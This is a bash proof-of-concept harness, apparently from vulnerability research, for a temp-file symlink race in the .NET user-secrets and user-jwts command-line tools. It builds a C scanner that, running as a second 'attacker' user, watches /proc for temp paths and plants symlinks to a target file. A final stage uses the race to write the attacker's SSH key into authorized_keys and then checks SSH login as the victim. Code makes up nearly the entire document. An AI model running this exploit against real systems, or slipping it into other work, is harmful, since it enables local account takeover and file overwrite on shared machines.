#!/bin/bash
# Synthetic, inert two-UID temp-path probe (diagnostic arms).
set -u

WORK=/tmp/v5e021
rm -rf "$WORK"
mkdir -p "$WORK/proj" "$WORK/slow" "$WORK/hook" "$WORK/fb" "$WORK/fbslow" "$WORK/fb2"
chmod 755 "$WORK"

echo "UTC_START=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "VICTIM_UID=$(id -u)"
dotnet --version
dotnet user-secrets --help 2>&1 | head -1

if ! id -u v5e021atk >/dev/null 2>&1; then
  sudo useradd -m -s /bin/bash v5e021atk
fi
sudo -H -u v5e021atk mkdir -p /home/v5e021atk/.ssh
if [ ! -f /home/v5e021atk/.ssh/id_ed25519 ]; then
  sudo -H -u v5e021atk ssh-keygen -q -t ed25519 -N '' -f /home/v5e021atk/.ssh/id_ed25519
fi
PUBKEY="$(sudo cat /home/v5e021atk/.ssh/id_ed25519.pub)"
echo "ATTACKER_UID=$(id -u v5e021atk) VICTIM_UID=$(id -u)"

# --- projects ---
cat > "$WORK/proj/Probe.csproj" <<'XML'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <UserSecretsId>V5E021-INERT-LINE-7f3a</UserSecretsId>
  </PropertyGroup>
</Project>
XML
cat > "$WORK/proj/Program.cs" <<'CS'
Console.WriteLine("INERT");
CS
cat > "$WORK/proj/global.json" <<'JSON'
{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }
JSON

python3 - <<'PY' > "$WORK/slow/SlowProbe.csproj"
print('<Project Sdk="Microsoft.NET.Sdk">')
print('  <PropertyGroup>')
print('    <OutputType>Exe</OutputType>')
print('    <TargetFramework>net11.0</TargetFramework>')
print('    <UserSecretsId>V5E021-SLOW-LINE-bb</UserSecretsId>')
for i in range(100000):
    print(f'    <V5E021P{i}>x</V5E021P{i}>')
print('  </PropertyGroup>')
print('</Project>')
PY
cp "$WORK/proj/Program.cs" "$WORK/slow/Program.cs"
cp "$WORK/proj/global.json" "$WORK/slow/global.json"

cat > "$WORK/hook/HookProbe.csproj" <<'XML'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <UserSecretsId>V5E021-HOOK-LINE-cc</UserSecretsId>
  </PropertyGroup>
  <Target Name="V5E021Delay" BeforeTargets="_ExtractUserSecretsMetadata">
    <Exec Command="sleep 5" />
  </Target>
</Project>
XML
cp "$WORK/proj/Program.cs" "$WORK/hook/Program.cs"
cp "$WORK/proj/global.json" "$WORK/hook/global.json"

cat > "$WORK/fb/Probe.cs" <<'CS'
#:property UserSecretsId=V5E021-FB-LINE-91c2

Console.WriteLine("INERT");
CS
cat > "$WORK/fb/global.json" <<'JSON'
{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }
JSON

python3 - <<'PY' > "$WORK/fbslow/Slow.cs"
print('#:property UserSecretsId=V5E021-FBSLOW-LINE-dd')
for i in range(20000):
    print(f'#:property V5E021P{i}=x')
print('')
print('Console.WriteLine("INERT");')
PY
cp "$WORK/fb/global.json" "$WORK/fbslow/global.json"

# --- scanner ---
cat > "$WORK/scanner.c" <<'CEOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>

static const char *keys[2] = {"_UserSecretsMetadataFile=", "getResultOutputFile="};
static const char *kinds[2] = {"meta", "result"};

static void stamp(char *buf, size_t n) {
    struct timespec rt; clock_gettime(CLOCK_REALTIME, &rt);
    struct tm tmv; gmtime_r(&rt.tv_sec, &tmv);
    snprintf(buf, n, "%02d:%02d:%02d.%03ld", tmv.tm_hour, tmv.tm_min, tmv.tm_sec, rt.tv_nsec / 1000000L);
}

int main(int argc, char **argv) {
    if (argc < 4) return 2;
    const char *target = argv[1];
    const char *logpath = argv[2];
    double seconds = atof(argv[3]);
    FILE *log = fopen(logpath, "a");
    if (!log) return 3;
    setvbuf(log, NULL, _IOLBF, 0);
    char ts[32]; stamp(ts, sizeof(ts));
    fprintf(log, "%s READY uid=%d target=%s\n", ts, (int)getuid(), target);
    struct timespec start; clock_gettime(CLOCK_MONOTONIC, &start);
    char last_fail[512] = "";
    char seen[256][256];
    int seen_count = 0;
    for (;;) {
        struct timespec now; clock_gettime(CLOCK_MONOTONIC, &now);
        double elapsed = (now.tv_sec - start.tv_sec) + (now.tv_nsec - start.tv_nsec) / 1000000000.0;
        if (elapsed > seconds) break;
        DIR *d = opendir("/proc");
        if (!d) continue;
        struct dirent *e;
        while ((e = readdir(d)) != NULL) {
            if (e->d_name[0] < '0' || e->d_name[0] > '9') continue;
            char p[64];
            snprintf(p, sizeof(p), "/proc/%s/cmdline", e->d_name);
            int fd = open(p, O_RDONLY);
            if (fd < 0) continue;
            char buf[8192];
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) continue;
            char comm[64] = "?";
            char cp[64];
            snprintf(cp, sizeof(cp), "/proc/%s/comm", e->d_name);
            int cfd = open(cp, O_RDONLY);
            if (cfd >= 0) {
                ssize_t cn = read(cfd, comm, sizeof(comm) - 1);
                close(cfd);
                if (cn > 0) {
                    comm[cn] = 0;
                    char *nl = strchr(comm, '\n');
                    if (nl) *nl = 0;
                }
            }
            buf[n] = 0;
            ssize_t off = 0;
            while (off < n) {
                const char *tok = buf + off;
                size_t tl = strnlen(tok, (size_t)(n - off));
                for (int k = 0; k < 2; k++) {
                    size_t kl = strlen(keys[k]);
                    const char *found = strstr(tok, keys[k]);
                    if (found != NULL) {
                        const char *val = found + kl;
                        size_t vl = strlen(val);
                        if (vl > 0 && vl < 500 && val[0] == '/') {
                            char path[512];
                            memcpy(path, val, vl); path[vl] = 0;
                            int known = 0;
                            for (int si = 0; si < seen_count; si++) {
                                if (strcmp(seen[si], path) == 0) { known = 1; break; }
                            }
                            if (!known && seen_count < 256) {
                                strncpy(seen[seen_count], path, 255);
                                seen[seen_count][255] = 0;
                                seen_count++;
                                if (symlink(target, path) == 0) {
                                    fprintf(log, "%s SEEN+PLANTED uid=%d kind=%s pid=%s comm=%s path=%s target=%s\n",
                                            ts, (int)getuid(), kinds[k], e->d_name, comm, path, target);
                                } else {
                                    fprintf(log, "%s SEEN uid=%d kind=%s pid=%s comm=%s path=%s target=%s symlink_errno=%d\n",
                                            ts, (int)getuid(), kinds[k], e->d_name, comm, path, target, errno);
                                }
                                fflush(log);
                            }
                        }
                    }
                }
                off += (ssize_t)tl + 1;
            }
        }
        closedir(d);
    }
    stamp(ts, sizeof(ts));
    fprintf(log, "%s SCAN_DONE\n", ts);
    fclose(log);
    return 0;
}
CEOF
gcc -O2 -o "$WORK/scanner" "$WORK/scanner.c" && chmod 755 "$WORK/scanner"
echo "SCANNER_BUILD_RC=$?"

# self-test
SELFTEST_TARGET="$WORK/selftest-target"
printf 'SELFTEST\n' > "$SELFTEST_TARGET"
chmod 644 "$SELFTEST_TARGET"
rm -f /tmp/v5e021-selftest-meta /tmp/v5e021-selftest.log
sudo -u v5e021atk "$WORK/scanner" "$SELFTEST_TARGET" /tmp/v5e021-selftest.log 6 &
SELFPID=$!
sleep 0.5
python3 -c 'import time; time.sleep(2)' "_UserSecretsMetadataFile=/tmp/v5e021-selftest-meta" >/dev/null 2>&1 &
sleep 2
if [ -L /tmp/v5e021-selftest-meta ]; then echo "SCANNER_SELFTEST=PLANTED"; else echo "SCANNER_SELFTEST=NO"; fi
wait "$SELFPID" 2>/dev/null || true
rm -f /tmp/v5e021-selftest-meta
cat /tmp/v5e021-selftest.log 2>/dev/null || true

TARGET="$WORK/marker-target"

start_scan() {
  local log="$1" secs="$2"
  rm -f "$log"
  sudo -u v5e021atk "$WORK/scanner" "$TARGET" "$log" "$secs" &
  local i
  for i in $(seq 1 50); do
    grep -q READY "$log" 2>/dev/null && break
    sleep 0.1
  done
}
stop_scan() {
  sudo pkill -f "$WORK/scanner" 2>/dev/null || true
  sleep 0.3
}
dump_scan() {
  local log="$1"
  echo "SCAN_LOG_BEGIN $log"
  grep -E "READY|SEEN|PLANTED|SCAN_DONE" "$log" 2>/dev/null | head -25
  echo "SCAN_LOG_END $log"
}

# --- arm1: normal project, metadata append ---
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
start_scan /tmp/v5e021-arm1-scan.log 90
cd "$WORK/proj" || exit 1
dotnet restore Probe.csproj --nologo > arm1-restore.log 2>&1
echo "ARM1_RESTORE_RC=$?"
arm1_hits=0
for i in $(seq 1 12); do
  printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
  echo "ARM1_START_$i=$(date -u +%H:%M:%S.%N)"
  dotnet user-secrets list --project Probe.csproj > "arm1-$i.log" 2>&1
  rc=$?
  echo "ARM1_END_$i=$(date -u +%H:%M:%S.%N) rc=$rc"
  if grep -q 'V5E021-INERT-LINE' "$TARGET"; then echo "ARM1_HIT_$i=YES"; arm1_hits=1; break; fi
done
stop_scan
echo "ARM1_HITS=$arm1_hits TARGET=$(tr '\n' '|' < "$TARGET")"
echo "ARM1_LOG1=$(head -4 arm1-1.log | tr '\n' '|' | cut -c1-400)"
dump_scan /tmp/v5e021-arm1-scan.log

# --- arm2: slow-evaluation project (no target hook), metadata append ---
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
start_scan /tmp/v5e021-arm2-scan.log 120
cd "$WORK/slow" || exit 1
dotnet restore SlowProbe.csproj --nologo > arm2-restore.log 2>&1
echo "ARM2_RESTORE_RC=$?"
arm2_hits=0
for i in $(seq 1 8); do
  printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
  echo "ARM2_START_$i=$(date -u +%H:%M:%S.%N)"
  dotnet user-secrets list --project SlowProbe.csproj > "arm2-$i.log" 2>&1
  rc=$?
  echo "ARM2_END_$i=$(date -u +%H:%M:%S.%N) rc=$rc"
  if grep -q 'V5E021-SLOW-LINE' "$TARGET"; then echo "ARM2_HIT_$i=YES"; arm2_hits=1; break; fi
done
stop_scan
echo "ARM2_HITS=$arm2_hits TARGET=$(tr '\n' '|' < "$TARGET")"
echo "ARM2_LOG1=$(head -4 arm2-1.log | tr '\n' '|' | cut -c1-400)"
dump_scan /tmp/v5e021-arm2-scan.log

# --- arm3: project-target delay (attacker project hook), metadata append ---
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
start_scan /tmp/v5e021-arm3-scan.log 60
cd "$WORK/hook" || exit 1
dotnet restore HookProbe.csproj --nologo > arm3-restore.log 2>&1
echo "ARM3_RESTORE_RC=$?"
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
echo "ARM3_START=$(date -u +%H:%M:%S.%N)"
dotnet user-secrets list --project HookProbe.csproj > arm3-1.log 2>&1
echo "ARM3_END=$(date -u +%H:%M:%S.%N) rc=$?"
arm3_hits=0
if grep -q 'V5E021-HOOK-LINE' "$TARGET"; then arm3_hits=1; fi
stop_scan
echo "ARM3_HITS=$arm3_hits TARGET=$(tr '\n' '|' < "$TARGET")"
echo "ARM3_LOG1=$(head -4 arm3-1.log | tr '\n' '|' | cut -c1-400)"
dump_scan /tmp/v5e021-arm3-scan.log

# --- arm4: normal file-based app, result-file overwrite ---
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
start_scan /tmp/v5e021-arm4-scan.log 90
cd "$WORK/fb" || exit 1
dotnet restore Probe.cs --nologo > arm4-restore.log 2>&1
echo "ARM4_RESTORE_RC=$?"
arm4_hits=0
for i in $(seq 1 12); do
  printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
  echo "ARM4_START_$i=$(date -u +%H:%M:%S.%N)"
  dotnet user-secrets list --project Probe.cs > "arm4-$i.log" 2>&1
  rc=$?
  echo "ARM4_END_$i=$(date -u +%H:%M:%S.%N) rc=$rc"
  if grep -q 'V5E021-FB-LINE' "$TARGET"; then echo "ARM4_HIT_$i=YES"; arm4_hits=1; break; fi
done
stop_scan
echo "ARM4_HITS=$arm4_hits TARGET=$(tr '\n' '|' < "$TARGET")"
echo "ARM4_LOG1=$(head -4 arm4-1.log | tr '\n' '|' | cut -c1-400)"
dump_scan /tmp/v5e021-arm4-scan.log

# --- arm5: slow-evaluation file-based app, result-file overwrite ---
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
start_scan /tmp/v5e021-arm5-scan.log 120
cd "$WORK/fbslow" || exit 1
dotnet restore Slow.cs --nologo > arm5-restore.log 2>&1
echo "ARM5_RESTORE_RC=$?"
arm5_hits=0
for i in $(seq 1 8); do
  printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
  echo "ARM5_START_$i=$(date -u +%H:%M:%S.%N)"
  dotnet user-secrets list --project Slow.cs > "arm5-$i.log" 2>&1
  rc=$?
  echo "ARM5_END_$i=$(date -u +%H:%M:%S.%N) rc=$rc"
  if grep -q 'V5E021-FBSLOW-LINE' "$TARGET"; then echo "ARM5_HIT_$i=YES"; arm5_hits=1; break; fi
done
stop_scan
echo "ARM5_HITS=$arm5_hits TARGET=$(tr '\n' '|' < "$TARGET")"
echo "ARM5_LOG1=$(head -4 arm5-1.log | tr '\n' '|' | cut -c1-400)"
dump_scan /tmp/v5e021-arm5-scan.log

# --- controls ---
cd "$WORK/proj" || exit 1
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
dotnet user-secrets list --project Probe.csproj > control-noattack.log 2>&1
echo "NO_ATTACK_RC=$? TARGET=$(tr '\n' '|' < "$TARGET")"

PRIV="$WORK/private"
mkdir -p "$PRIV"; chmod 700 "$PRIV"
printf 'ORIGINAL\n' > "$TARGET"
rm -f /tmp/v5e021-priv-scan.log
sudo -u v5e021atk "$WORK/scanner" "$TARGET" /tmp/v5e021-priv-scan.log 20 &
for i in $(seq 1 50); do grep -q READY /tmp/v5e021-priv-scan.log 2>/dev/null && break; sleep 0.1; done
TMPDIR="$PRIV" dotnet user-secrets list --project Probe.csproj > control-private.log 2>&1
echo "PRIVATE_RC=$? TARGET=$(tr '\n' '|' < "$TARGET")"
stop_scan
dump_scan /tmp/v5e021-priv-scan.log

# --- downstream: slow file-based app overwrites authorized_keys with attacker key ---
cd "$WORK/fb2" || exit 1
AUTH="/home/runner/.ssh/authorized_keys"
mkdir -p /home/runner/.ssh; chmod 700 /home/runner/.ssh
printf 'ORIGINAL-AUTH\n' > "$AUTH"; chmod 600 "$AUTH"
if ! command -v sshd >/dev/null 2>&1; then
  sudo apt-get update -qq >/dev/null 2>&1
  sudo apt-get install -y -qq openssh-server >/dev/null 2>&1
fi
sudo mkdir -p /run/sshd
sudo ssh-keygen -A >/dev/null 2>&1
sudo /usr/sbin/sshd -p 2222 \
  -o PasswordAuthentication=no -o PubkeyAuthentication=yes -o PermitRootLogin=no \
  -o AuthorizedKeysFile=.ssh/authorized_keys -o StrictModes=yes \
  -o PidFile=/tmp/v5e021-sshd.pid -E /tmp/v5e021-sshd.log 2>/dev/null || true
sleep 1
echo "SSHD_PRESENT=$(pgrep -c sshd 2>/dev/null || echo 0)"

ssh_try() {
  sudo -H -u v5e021atk ssh -i /home/v5e021atk/.ssh/id_ed25519 -p 2222 \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o BatchMode=yes -o PasswordAuthentication=no -o ConnectTimeout=5 \
    runner@127.0.0.1 'id -un; printf V5E021_SSH_OK' 2>&1
}
BEFORE_OUT="$(ssh_try)"; BEFORE_RC=$?
echo "SSH_BEFORE_RC=$BEFORE_RC"
echo "SSH_BEFORE_OUT=$(printf '%s' "$BEFORE_OUT" | tr '\n' '|' | cut -c1-250)"

python3 - "$PUBKEY" <<'PY' > App.cs
import sys
key = sys.argv[1]
print(f'#:property UserSecretsId="{key}"')
for i in range(20000):
    print(f'#:property V5E021P{i}=x')
print('')
print('Console.WriteLine("INERT");')
PY
dotnet restore App.cs --nologo > fb2-restore.log 2>&1
echo "FB2_RESTORE_RC=$?"
start_scan /tmp/v5e021-auth-scan.log 90
AUTH_HITS=0
for i in $(seq 1 8); do
  printf 'ORIGINAL-AUTH\n' > "$AUTH"; chmod 600 "$AUTH"
  echo "AUTH_START_$i=$(date -u +%H:%M:%S.%N)"
  dotnet user-jwts list --file App.cs > "auth-$i.log" 2>&1
  rc=$?
  echo "AUTH_END_$i=$(date -u +%H:%M:%S.%N) rc=$rc"
  if grep -q 'ssh-ed25519' "$AUTH"; then echo "AUTH_HIT_$i=YES"; AUTH_HITS=1; break; fi
done
stop_scan
echo "AUTH_HITS=$AUTH_HITS AUTH_HEAD=$(head -1 "$AUTH" | cut -c1-100)"
echo "AUTH_LOG1=$(head -4 auth-1.log | tr '\n' '|' | cut -c1-400)"
dump_scan /tmp/v5e021-auth-scan.log

AFTER_OUT="$(ssh_try)"; AFTER_RC=$?
echo "SSH_AFTER_RC=$AFTER_RC"
echo "SSH_AFTER_OUT=$(printf '%s' "$AFTER_OUT" | tr '\n' '|' | cut -c1-250)"

echo "UTC_END=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
